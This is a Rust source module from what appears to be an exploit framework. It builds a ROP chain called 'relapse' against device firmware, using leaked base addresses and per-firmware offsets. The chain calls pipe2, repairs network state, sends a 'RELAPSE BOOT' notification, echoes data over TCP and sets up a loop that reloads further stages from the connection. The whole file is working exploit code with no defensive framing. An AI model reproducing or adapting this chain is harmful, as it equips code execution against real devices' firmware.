pub mod offsets;
pub mod orchestrator;
pub mod stages;

pub use orchestrator::RelapseOrchestrator;

use crate::firmware::Firmware;
use crate::rop::{builder::RopBuilder, N_OFF_CONN_FD};

const RELOAD_SIZE: u64 = 0x7000;

pub fn build_chain_relapse(
    n: u64,
    lc: u64,
    lk: u64,
    base: u64,
    _kernel_base: u64,
    fw: &Firmware,
) -> Vec<u8> {
    let sn = fw.sn;
    let buf_off = sn.buf_recv;
    let buf = n + buf_off;
    let chain_b = n + buf_off + 0x41E90;
    let conn_fd_loc = n + N_OFF_CONN_FD;
    let pool_fd_loc = buf + 0x1000;

    let mut r = RopBuilder::new(n, lc, lk, base, fw.clone());
    r.set_conn_fd_loc(conn_fd_loc);

    let mp_slot = r.pos() + 8;
    r.pop_rdi(0);
    r.pop_rsi(0);
    r.call_lk(fw.lk.pipe2);
    r.repair_net_state();

    r.align();
    r.set_args(conn_fd_loc, pool_fd_loc, 8, None);
    r.call_n(sn.plt_memcpy);

    r.nop();
    let m0 = r.pos() + 8;
    r.pop_rdi(0);
    r.call_n(sn.sendnotif);

    let buf_slot = r.tcp_send(8);

    r.reload_loop(chain_b, RELOAD_SIZE, Some(conn_fd_loc), None);

    let echo_data = {
        let mut d = Vec::new();
        d.extend_from_slice(&0xDEADBEEFu32.to_le_bytes());
        d.extend_from_slice(&0xCAFEF00Du32.to_le_bytes());
        d
    };
    let echo = r.place(&echo_data);
    r.place(&vec![0u8; 1400]);
    let mp = r.place(&[0u8; 8]);
    let s0 = r.place(b"RELAPSE BOOT\0");

    r.set(mp_slot, r.addr(mp));
    r.set(m0, r.addr(s0));
    r.set(buf_slot, r.addr(echo));
    r.build(false)
}
